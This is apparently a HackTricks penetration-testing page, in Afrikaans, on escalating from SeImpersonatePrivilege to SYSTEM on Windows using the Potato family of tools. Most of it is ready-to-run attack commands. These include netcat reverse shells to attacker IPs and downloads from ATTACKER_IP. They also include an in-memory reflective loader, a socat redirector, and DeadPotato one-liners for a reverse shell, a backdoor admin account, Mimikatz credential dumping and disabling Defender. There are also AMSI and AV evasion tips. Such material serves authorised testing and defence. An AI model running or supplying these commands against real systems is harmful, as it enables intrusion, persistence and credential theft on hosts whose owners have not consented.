# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato werk nie** op Windows Server 2019 en Windows 10 bou 1809 en later nie. Tog [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) kan gebruik word om **dieselfde voorregte te benut en toegang op `NT AUTHORITY\SYSTEM`** -vlak te verkry. Hierdie [blogplasing](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) bespreek die `PrintSpoofer`-nutsding in diepte, wat gebruik kan word om nabootsingsvoorregte op Windows 10- en Server 2019-gashere te misbruik waar JuicyPotato nie meer werk nie.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> ’n Moderne alternatief wat in 2024–2025 gereeld bygewerk word, is SigmaPotato (’n vurk van GodPotato) wat gebruik in die geheue/.NET-refleksie en uitgebreide bedryfstelselondersteuning byvoeg. Sien die vinnige gebruik hieronder en die bewaarplek in Verwysings.

Verwante bladsye vir agtergrond en handmatige tegnieke:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Vereistes en algemene slaggate

Al die volgende tegnieke berus daarop dat ’n bevoorregte diens wat nabootsing ondersteun, misbruik word vanuit ’n konteks met een van hierdie voorregte:

- SeImpersonatePrivilege (die algemeenste) of SeAssignPrimaryTokenPrivilege
- Hoë integriteit word nie vereis as die teken reeds SeImpersonatePrivilege het nie (tipies vir baie diensrekeninge soos IIS AppPool, MSSQL, ens.)

Kontroleer voorregte vinnig:

```cmd
whoami /priv | findstr /i impersonate
```

Operasionele notas:

- As jou dop onder ’n beperkte teken loop wat nie SeImpersonatePrivilege het nie (algemeen vir Local Service/Network Service in sommige kontekste), herwin die rekening se verstekvoorregte met FullPowers en voer dan ’n Potato uit. Voorbeeld: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- ’n Proses se teken kan minder voorregte hê as ’n ander teken vir dieselfde diensrekening of aanmeldingsessie. In sommige konfigurasies kan ’n benoemde-pypkliënt in dieselfde sessie ’n ander teken met SeImpersonatePrivilege beskikbaar stel, maar die diens se gekonfigureerde `RequiredPrivileges` en `whoami /priv` beskryf verskillende dinge en bewys nie dat so ’n teken beskikbaar is nie. Verifieer die werklike teken voordat jy ’n nabootsingsroete oorweeg.
- PrintSpoofer vereis dat die Print Spooler-diens loop en bereikbaar is via die plaaslike RPC-eindpunt (spoolss). In geharde omgewings waar Spooler ná PrintNightmare gedeaktiveer is, verkies RoguePotato/GodPotato/DCOMPotato/EfsPotato.
- RoguePotato vereis ’n OXID-oplosser wat via TCP/135 bereikbaar is. As uitgaande verkeer geblokkeer word, gebruik ’n herleier/poortaanstuurder (sien die voorbeeld hieronder). Kontroleer watter vlae deur die betrokke bouweergawe ondersteun word.
- EfsPotato/SharpEfsPotato misbruik MS-EFSR; probeer alternatiewe pype (lsarpc, efsrpc, samr, lsass, netlogon) as een pyp geblokkeer is.
- Fout 0x6d3 tydens RpcBindingSetAuthInfo dui gewoonlik op ’n onbekende/nie-ondersteunde RPC-verifikasiediens; probeer ’n ander pyp/vervoer of maak seker die teikendiens loop.
- “Alles-insluitende” vurke soos DeadPotato bundel ekstra loonvragmodules (Mimikatz/SharpHound/Defender af) wat die skyf raak; verwag meer EDR-opsporing as met die afgeslankte oorspronklikes.

## <span class="translation-source-anchor" id="quick-demo"></span>Vinnige demonstrasie

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- Jy kan -i gebruik om ’n interaktiewe proses in die huidige konsole te begin, of -c om ’n eenreël-opdrag uit te voer.
- Die Spooler-diens word vereis. As dit gedeaktiveer is, sal dit misluk.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

In die [gebruik volgens die stroomopprojek](https://github.com/antonioCoco/RoguePotato#usage) verskaf `-e` die opdrag, kies `-l` die plaaslike resolverpoort, en kies die opsionele `-c` ’n CLSID. As COM-aktivering ’n diens begin waarvan die uitvoerbare lêer se pad reeds gewysig is, kan daardie diens sy gewysigde opdrag uitvoer onafhanklik van token-nabootsing; ondersoek die diens se konfigurasie voordat waargenome SYSTEM-uitvoering aan hierdie tegniek toegeskryf word.

As uitgaande poort 135 geblokkeer is, stuur die OXID-resolver via socat op jou herleidingstelsel:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato is ’n nuwer primitief vir COM-misbruik, wat laat in 2022 vrygestel is en die **PrintNotify** -diens teiken in plaas van Spooler/BITS. Die binêre lêer skep ’n instansie van die PrintNotify COM-bediener, vervang ’n vals `IUnknown`, en aktiveer dan ’n bevoorregte terugroep deur `CreatePointerMoniker`. Wanneer die PrintNotify-diens (wat as **SYSTEM** loop) terugskakel, dupliseer die proses die terugontvange token en begin die verskafte loonvrag met volle voorregte.<sup>[[13]](#references)</sup>

Belangrike bedryfsnotas:

* Werk op Windows 10/11 en Windows Server 2012–2022, mits die Print Workflow/PrintNotify-diens geïnstalleer is (dit is teenwoordig selfs wanneer die verouderde Spooler ná PrintNightmare gedeaktiveer is).
* Die oproepkonteks moet **SeImpersonatePrivilege** hê (tipies vir IIS APPPOOL-, MSSQL- en geskeduleerde-taak-diensrekeninge).
* Aanvaar óf ’n direkte opdrag óf ’n interaktiewe modus, sodat jy in die oorspronklike konsole kan bly. Voorbeeld:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Omdat dit uitsluitlik op COM gebaseer is, is geen benoemde-pyp-luisteraars of eksterne herleidingstelsels nodig nie, wat dit ’n direkte plaasvervanger maak op gashere waar Defender RoguePotato se RPC-binding blokkeer.

Bedreigingsakteurs soos Ink Dragon laat PrintNotifyPotato onmiddellik loop nadat hulle ViewState-RCE op SharePoint verkry het, om van die `w3wp.exe`-werker na SYSTEM oor te skakel voordat hulle ShadowPad installeer.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Wenk: As een pyp misluk of EDR dit blokkeer, probeer die ander ondersteunde pype:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- Werk op Windows 8/8.1–11 en Server 2012–2022 wanneer SeImpersonatePrivilege teenwoordig is.
- Kry die binêre lêer wat by die geïnstalleerde looptydomgewing pas (bv. `GodPotato-NET4.exe` op moderne Server 2022).
- As jou aanvanklike uitvoeringsprimitief ’n webshell/UI met kort time-outs is, stel die loonvrag as ’n skrip beskikbaar en vra GodPotato om dit uit te voer in plaas van ’n lang inlyn-opdrag.<sup>[[12]](#references)</sup>

Vinnige patroon om dit beskikbaar te stel vanaf ’n skryfbare IIS-webwortel:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![beeld](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato bied twee variante wat diens-DCOM-objekte teiken wat by verstek RPC_C_IMP_LEVEL_IMPERSONATE gebruik. Bou of gebruik die binaries wat voorsien word en voer jou opdrag uit:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (bygewerkte GodPotato-vurk)

SigmaPotato voeg moderne geriewe by, soos uitvoering in die geheue via .NET-refleksie en ’n helper vir ’n PowerShell-omgekeerde dop.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Bykomende voordele in bouweergawes van 2024–2025 (v1.2.x):
- Ingeboude vlag vir ’n omgekeerde dop, `--revshell`, en die verwydering van die PowerShell-limiet van 1024 karakters, sodat jy lang loonvragte wat AMSI omseil in een slag kan uitvoer.
- Refleksievriendelike sintaksis (`[SigmaPotato]::Main()`), plus ’n rudimentêre truuk om AV te ontduik via `VirtualAllocExNuma()` om eenvoudige heuristieke te fnuik.
- Afsonderlike `SigmaPotatoCore.exe` wat teen .NET 2.0 saamgestel is vir PowerShell Core-omgewings.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (GodPotato-herwerking uit 2024 met modules)

DeadPotato behou die GodPotato OXID/DCOM-nabootsingsketting, maar sluit helperfunksies vir ná uitbuiting in, sodat operateurs onmiddellik SYSTEM-regte kan verkry en volharding/versameling kan uitvoer sonder bykomende gereedskap.<sup>[[15]](#references)</sup>

Algemene modules (vereis almal SeImpersonatePrivilege):

- `-cmd "<cmd>"` — begin ’n arbitrêre opdrag as SYSTEM.
- `-rev <ip:port>` — vinnige omgekeerde dop.
- `-newadmin user:pass` — skep ’n plaaslike administrateur vir volharding.
- `-mimi sam|lsa|all` — plaas Mimikatz en voer dit uit om geloofsbriewe te onttrek (raak aan skyf; opvallend).
- `-sharphound` — voer SharpHound-versameling as SYSTEM uit.
- `-defender off` — skakel Defender se intydse beskerming af (baie opvallend).

Voorbeelde van eenreël-opdragte:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Omdat dit ekstra binaries bevat, kan jy meer AV/EDR-waarskuwings verwag; gebruik die kleiner GodPotato/SigmaPotato wanneer stealth belangrik is.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [PrintSpoofer – Misbruik van nabootsingsregte op Windows 10 en Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [Geen JuicyPotato meer nie? Ou storie, verwelkom RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – Herstel verstek-tokenregte vir diensrekeninge](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — WMP NTLM-lek → NTFS-aansluiting na webwortel-RCE → FullPowers + GodPotato na SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — LibreOffice-makro → IIS-webshell → GodPotato na SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Binne-in Ink Dragon: Onthulling van die aflosnetwerk en die innerlike werking van ’n sluipende offensiewe operasie](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – GodPotato-herwerking met ingeboude modules vir na-uitbuiting](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
